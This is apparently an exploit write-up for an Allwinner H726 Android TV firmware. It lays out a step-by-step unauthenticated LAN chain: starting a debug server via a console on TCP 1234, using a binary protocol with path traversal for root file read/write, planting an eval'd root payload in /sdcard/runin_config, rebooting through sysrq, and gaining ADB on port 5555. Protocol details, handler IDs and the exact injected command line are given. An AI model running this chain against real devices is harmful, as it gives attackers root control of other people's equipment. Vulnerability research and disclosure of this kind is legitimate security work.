# Technical chain

Tested firmware: Allwinner H726 (`sun50iw15p1`, `hermes`), ADT-3,
Android 14, build `eng.qurry.20251201.111122`, kernel `5.15.167`,
`ro.adb.secure=0`, `ro.debuggable=1`, SELinux permissive.

Everything below is reachable from the LAN with no credentials.

## 1. CF-Vision display console — TCP 1234

Owner: `tvserver` (`/vendor/bin/hw/tvserver`), the display HAL. The debug shell
is provided by the `lib_dp_*` vendor libraries.

The console is a telnet-ish line protocol with a short idle window:

- The server sends telnet IAC negotiation and a banner, then closes an idle
  connection after roughly 0.7–1 s.
- Responding `IAC DO SUPPRESS-GO-AHEAD` (`ff fd 03`) shortly after connect and
  sending a command line at about 0.55 s reliably gets a command processed.
- The service is flaky under repeated connections; retry is required.

Send:

```text
dbgs start\r\n
```

The `dbgs` command handler starts a debugging server thread.

Relevant command list on this firmware:

```text
vbi swpll crtc vhdmi pq win wce bs app dbgs haltest hal matest ma hdmirx reg log clear help
```

## 2. dbgs server — TCP 65529

The server comes from `/vendor/lib/lib_dp_dbgs.so` (paths in logs:
`vendor/vs/display_driver_1/dbgsvr/debug.cpp` and `.../debug/dbgs_dbg.c`).
It listens on `0.0.0.0:65529` (`0xfff9`), accepts up to 100 clients, and
creates a thread when started.

### Wire protocol

```text
request  : <cmd:u16 LE> <payload_len:u16 LE> <payload[payload_len]>
response : <resp_len:u16 LE> <response[resp_len]>
```

Handlers are looked up in a 45-entry table of `{u16/u32 id, function pointer}`.
Useful handler IDs:

| ID | Function | Payload | Response |
|---|---|---|---|
| `0x01` | ping / version | empty | `03 00` (2 bytes) |
| `0x18` | `OPEN` | `byte0, byte1, filename\0` | `int32 fd` |
| `0x24` | `READ` | `int32 fd, u32 len` | `int32 nread`, then `nread` bytes |
| `0x25` | `WRITE` | `int32 fd, u32 len`, then `len` bytes | `int32 written` |
| `0x26` | `FSTAT` | `int32 fd` | `int32 size` (st_size) |

Avoid sending unknown command IDs: the table lookup can end up reading past the
implemented entries and jump to a bad pointer (it can kill the server thread).
Restart it with `dbgs start` on TCP 1234 if needed.

Avoid handler `0x19` (`CLOSE`): it calls `close(fd)` followed by fixed
`system("sync")` and `system("umount /tmp")`, which can block the debug server.
The script intentionally leaves its fds open instead.

### OPEN handler and path traversal

`OPEN` builds the path as:

```text
/Reserve0/mips/<filename>
```

`mkdir("/Reserve0/mips", 0755)` is attempted first. If `open()` fails, the
handler runs:

```text
system("mount -t vfat /dev/block/mmcblk0p4 /tmp")
```

and retries with:

```text
/tmp/<filename>
```

There is **no filtering of `..`**. Passing `../../<absolute path>` resolves to
the root directory. `tvserver` runs as `root`, so the same handler gives
root-level file read/write.

Open flag byte mapping (from the disassembly):

| byte0 | byte1 | Linux flags |
|---|---|---|
| nonzero | nonzero | `O_RDWR | O_CREAT | O_TRUNC` (`0x242`) |
| 0 | nonzero | `O_WRONLY` (`1`) |
| nonzero | 0 | `O_RDONLY` (`0`) |
| 0 | 0 | invalid |

## 3. `/system/bin/runin.sh` boot hook

`/system/etc/init/runin.rc` contains:

```text
on property:sys.boot_completed=1
    start runin_test

service runin_test /system/bin/runin.sh
    oneshot
    disabled
    user root
    group root shell system media_rw wakelock
    seclabel u:r:shell:s0
```

At boot completion, `runin.sh` reads:

```text
DEFAULT_CONFIG_FILE=/system/etc/runin_config
CUSTOM_CONFIG_FILE=/sdcard/runin_config
```

If `/sdcard/runin_config` exists, every line starting with `loop=` is passed to
`eval` as root. The payload written by the script is:

```text
loop=1;settings put global adb_enabled 1;settings put global development_settings_enabled 1;setprop persist.sys.usb.config adb;setprop service.adb.tcp.port 5555;setprop persist.adb.tcp.port 5555;setprop ctl.start adbd;sleep 2;setprop ctl.restart adbd
```

## 4. Reboot via sysrq

`/proc/sys/kernel/sysrq` starts as `0`. Through the dbgs file primitives:

1. Write `1` to `/proc/sys/kernel/sysrq`.
2. Write `s` (sync) to `/proc/sysrq-trigger`, wait about 1 s.
3. Write `b` (reboot) to `/proc/sysrq-trigger`.

The request for `b` may time out because the device reboots immediately.

## 5. ADB comes up

On boot completion, `runin.sh` runs the `loop=` line as root:

- `settings put global adb_enabled 1`
- `setprop persist.sys.usb.config adb`
- `setprop service.adb.tcp.port 5555`
- `setprop persist.adb.tcp.port 5555`
- `setprop ctl.start adbd` / after 2 s `setprop ctl.restart adbd`

Because `ro.adb.secure=0`, no RSA prompt occurs. `adb connect IP:5555` becomes
`device`.

## Failure recovery

- Console TCP 1234 normally remains up even if the dbgs thread dies. Re-send
  `dbgs start` to recreate the server.
- If any intermediate step fails after writing `/sdcard/runin_config`, a reboot
  triggers the same ADB setup.
- To clear the hook after ADB is working, see the Cleanup section in the README.
